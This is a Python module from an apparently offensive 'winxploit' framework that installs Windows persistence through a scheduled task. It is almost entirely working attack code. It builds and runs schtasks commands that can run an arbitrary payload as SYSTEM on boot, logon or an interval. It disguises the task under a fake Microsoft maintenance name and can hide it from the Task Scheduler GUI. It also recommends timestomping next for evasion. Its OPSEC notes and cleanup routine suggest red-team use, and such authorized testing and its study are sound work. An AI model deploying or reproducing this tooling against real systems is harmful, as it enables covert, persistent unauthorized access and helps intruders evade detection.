"""
winxploit.modules.persistence.scheduled_task - Scheduled Task Persistence
==========================================================================

Establishes persistence by creating a Windows Scheduled Task with a boot,
logon, daily, or interval-based trigger.  The task survives reboots and
re-fires according to the configured trigger.

**Mechanism**: Uses ``schtasks.exe`` (or PowerShell ``Register-ScheduledTask``)
to create a new scheduled task.  Supports SYSTEM and user execution contexts
as well as a ``HIDDEN`` flag to suppress the task from the GUI.

OPSEC considerations:
    - **MEDIUM**: Scheduled tasks are a well-known persistence mechanism.
      Task creation generates Event ID 4698 in the Security log and can be
      detected by EDR products monitoring ``schtasks.exe`` invocations.
    - The task XML definition is stored on disk at
      ``C:\\Windows\\System32\\Tasks\\<TaskName>``.

Prerequisites:
    - For ``RUN_AS=system``: local Administrator access is required.
    - For ``RUN_AS=user``: any user-level session is sufficient.

MITRE ATT&CK: T1053.005 (Scheduled Task/Job: Scheduled Task)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_TASKS_DIR = r"C:\Windows\System32\Tasks"

# schtasks trigger schedule strings
_TRIGGER_MAP = {
    "boot": "ONSTART",
    "logon": "ONLOGON",
    "daily": "DAILY",
    "interval": "MINUTE",
}


class ScheduledTaskPersistence(BaseModule):
    """Establish persistence via a Windows Scheduled Task.

    Creates a scheduled task with a configurable trigger (boot, logon,
    daily, or minute-interval) that executes a payload command.  The module
    supports running as SYSTEM or the current user and can optionally hide
    the task from the Task Scheduler GUI.

    Workflow:
        1. Validate options and check privileges.
        2. Build the ``schtasks /Create`` command.
        3. Execute the creation command.
        4. Verify the task exists with ``schtasks /Query``.
        5. Optionally set the hidden attribute via XML modification.
        6. Record the artifact.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/scheduled_task"
    description = (
        "Create a persistent scheduled task that executes a payload on "
        "boot, logon, daily, or at a fixed minute interval"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1053/005/",
        "https://docs.microsoft.com/en-us/windows/win32/taskschd/task-scheduler-start-page",
        "https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks-create",
    ]
    mitre_attack = ["T1053.005"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Scheduled task creation (Security Event ID 4698)",
        "Task XML file in C:\\Windows\\System32\\Tasks",
        "schtasks.exe process creation (Sysmon Event ID 1)",
        "Process creation at trigger time",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _task_created: bool
    _task_name: str

    def __init__(self) -> None:
        self._task_created = False
        self._task_name = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="TASK_NAME",
            description="Name for the scheduled task",
            option_type=OptionType.STRING,
            required=True,
            default="\\Microsoft\\Windows\\Maintenance\\SystemHealthCheck",
        )
        self.register_option(
            name="TRIGGER",
            description="Task trigger type",
            option_type=OptionType.ENUM,
            required=True,
            default="logon",
            choices=["boot", "logon", "daily", "interval"],
        )
        self.register_option(
            name="COMMAND",
            description="Command / binary path to execute",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="INTERVAL",
            description="Repetition interval in minutes (used with 'interval' trigger)",
            option_type=OptionType.INTEGER,
            required=False,
            default=60,
        )
        self.register_option(
            name="RUN_AS",
            description="Execution context for the task",
            option_type=OptionType.ENUM,
            required=True,
            default="user",
            choices=["system", "user"],
        )
        self.register_option(
            name="HIDDEN",
            description="Hide the task from the Task Scheduler GUI",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for scheduled task persistence.

        Validates:
            1. Target is Windows.
            2. schtasks.exe is available.
            3. Sufficient privileges for the chosen RUN_AS context.
            4. Task name is not already taken.
        """
        task_name = self.get_option("TASK_NAME")
        run_as = str(self.get_option("RUN_AS")).lower()

        try:
            # Windows check
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0 or "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be Windows"
                )

            # schtasks availability
            stdout, _, rc = await self._exec(session, "where schtasks.exe")
            if rc != 0:
                return CheckResult.not_vulnerable(
                    details="schtasks.exe not found on target"
                )

            # Privileges for SYSTEM context
            if run_as == "system":
                is_admin = await self._is_admin(session)
                if not is_admin:
                    return CheckResult.not_vulnerable(
                        details=(
                            "RUN_AS=system requires Administrator privileges "
                            "which are not available"
                        )
                    )

            # Task name collision check
            stdout, _, rc = await self._exec(
                session,
                f'schtasks /Query /TN "{task_name}" 2>nul',
            )
            if rc == 0 and task_name.split("\\")[-1].lower() in stdout.lower():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"Task '{task_name}' already exists -- will be "
                        "replaced with /F flag"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"Scheduled task persistence available -- schtasks.exe "
                    f"present, task name '{task_name}' is free"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Create the scheduled task for persistence.

        Steps:
            1. Build the schtasks /Create command.
            2. Execute the creation.
            3. Verify the task was created.
            4. Apply the hidden attribute if requested.
            5. Record artifacts.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- Scheduled Task")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        task_name = self.get_option("TASK_NAME")
        trigger = str(self.get_option("TRIGGER")).lower()
        command = self.get_option("COMMAND")
        interval = self.get_option("INTERVAL") or 60
        run_as = str(self.get_option("RUN_AS")).lower()
        hidden = self.get_option("HIDDEN")

        self._task_name = task_name

        # Resolve the schedule keyword
        schedule = _TRIGGER_MAP.get(trigger, "ONLOGON")

        output_lines.append(f"[*] Task name  : {task_name}")
        output_lines.append(f"[*] Trigger    : {trigger} (schedule={schedule})")
        output_lines.append(f"[*] Command    : {command}")
        output_lines.append(f"[*] Run as     : {run_as}")
        output_lines.append(f"[*] Hidden     : {hidden}")
        if trigger == "interval":
            output_lines.append(f"[*] Interval   : every {interval} minute(s)")
        output_lines.append("")

        try:
            # Privilege check for SYSTEM
            if run_as == "system":
                output_lines.append(
                    "[*] Checking Administrator privileges for SYSTEM context ..."
                )
                is_admin = await self._is_admin(session)
                if not is_admin:
                    return ModuleResult.failure(
                        error="RUN_AS=system requires Administrator privileges",
                        output="\n".join(output_lines),
                    )
                output_lines.append("[+] Administrator privileges confirmed")
                output_lines.append("")

            # Build schtasks command
            output_lines.append("[*] Building schtasks creation command ...")
            schtasks_cmd = self._build_create_command(
                task_name, schedule, command, run_as, interval, trigger,
            )
            output_lines.append(f"[*] Command: {schtasks_cmd}")
            output_lines.append("")

            # Execute creation
            output_lines.append("[*] Creating scheduled task ...")
            stdout, stderr, rc = await self._exec(session, schtasks_cmd)

            if rc != 0:
                error_detail = stderr.strip() or stdout.strip()
                return ModuleResult.failure(
                    error=f"Scheduled task creation failed: {error_detail}",
                    output="\n".join(output_lines),
                )

            self._task_created = True
            output_lines.append(f"[+] Task '{task_name}' created successfully")

            # Track task XML artifact
            task_name.replace("\\", "/").strip("/")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.SCHEDULED_TASK,
                    path=task_name,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'schtasks /Delete /TN "{task_name}" /F',
                    description=(
                        f"Scheduled task '{task_name}' with {trigger} trigger "
                        f"executing {command}"
                    ),
                )
            )
            output_lines.append("")

            # Verify task
            output_lines.append("[*] Verifying task creation ...")
            stdout, _, rc = await self._exec(
                session,
                f'schtasks /Query /TN "{task_name}" /V /FO LIST 2>nul',
            )
            if rc == 0 and stdout.strip():
                output_lines.append("[+] Task verified:")
                for line in stdout.strip().splitlines()[:15]:
                    line = line.strip()
                    if line:
                        output_lines.append(f"    {line}")
            else:
                output_lines.append(
                    "[!] Could not verify task (may still be created)"
                )
            output_lines.append("")

            # Apply hidden attribute via PowerShell if requested
            if hidden:
                output_lines.append("[*] Setting task hidden attribute ...")
                hide_result = await self._set_hidden(session, task_name)
                if hide_result:
                    output_lines.append(
                        "[+] Task hidden from Task Scheduler GUI"
                    )
                else:
                    output_lines.append(
                        "[!] Failed to set hidden attribute -- task is still "
                        "visible in the GUI"
                    )
                output_lines.append("")

            # Summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    Task     : {task_name}")
            output_lines.append(f"    Trigger  : {trigger}")
            ctx = "NT AUTHORITY\\SYSTEM" if run_as == "system" else "Current User"
            output_lines.append(f"    Context  : {ctx}")
            cleanup_str = f'schtasks /Delete /TN "{task_name}" /F'
            output_lines.append(f"    Cleanup  : {cleanup_str}")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Scheduled task persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "scheduled_task",
                "task_name": task_name,
                "trigger": trigger,
                "schedule": schedule,
                "command": command,
                "run_as": run_as,
                "hidden": hidden,
                "interval_minutes": interval if trigger == "interval" else None,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1053.005"],
            next_recommended=[
                "persistence/registry_run",
                "persistence/wmi_event",
                "evasion/timestomp",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the scheduled task to undo persistence.

        Returns ``True`` if the task was successfully deleted.
        """
        if not self._task_created or not self._task_name:
            return True

        try:
            del_cmd = f'schtasks /Delete /TN "{self._task_name}" /F'
            stdout, stderr, rc = await self._exec(session, del_cmd)

            if rc == 0 or "success" in (stdout + stderr).lower():
                self._task_created = False
                return True

            # Verify deletion
            stdout, _, rc = await self._exec(
                session,
                f'schtasks /Query /TN "{self._task_name}" 2>nul',
            )
            if rc != 0:
                self._task_created = False
                return True

            return False
        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    def _build_create_command(
        self,
        task_name: str,
        schedule: str,
        command: str,
        run_as: str,
        interval: int,
        trigger: str,
    ) -> str:
        """Build the ``schtasks /Create`` command string."""
        parts = [
            "schtasks",
            "/Create",
            f'/TN "{task_name}"',
            f"/SC {schedule}",
            f'/TR "{command}"',
            "/F",  # Force overwrite
        ]

        # Trigger-specific arguments
        if trigger == "interval":
            parts.append(f"/MO {interval}")
        elif trigger == "daily":
            parts.append("/MO 1")

        # Run level / user context
        if run_as == "system":
            parts.append('/RU "NT AUTHORITY\\SYSTEM"')
            parts.append("/RL HIGHEST")
        else:
            parts.append("/RL LIMITED")

        return " ".join(parts)

    async def _set_hidden(self, session: Any, task_name: str) -> bool:
        """Set the hidden attribute on a scheduled task via PowerShell.

        Modifies the task XML to include ``<Hidden>true</Hidden>``.
        """
        ps_cmd = (
            f'powershell.exe -NoProfile -Command "'
            f"$task = Get-ScheduledTask -TaskName '{task_name.split(chr(92))[-1]}' "
            f"-ErrorAction SilentlyContinue; "
            f"if ($task) {{ "
            f"$task.Settings.Hidden = $true; "
            f"Set-ScheduledTask -InputObject $task; "
            f"Write-Output 'HIDDEN_SET' "
            f"}} else {{ Write-Output 'TASK_NOT_FOUND' }}"
            f'"'
        )
        stdout, _, rc = await self._exec(session, ps_cmd)
        return rc == 0 and "HIDDEN_SET" in stdout

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()
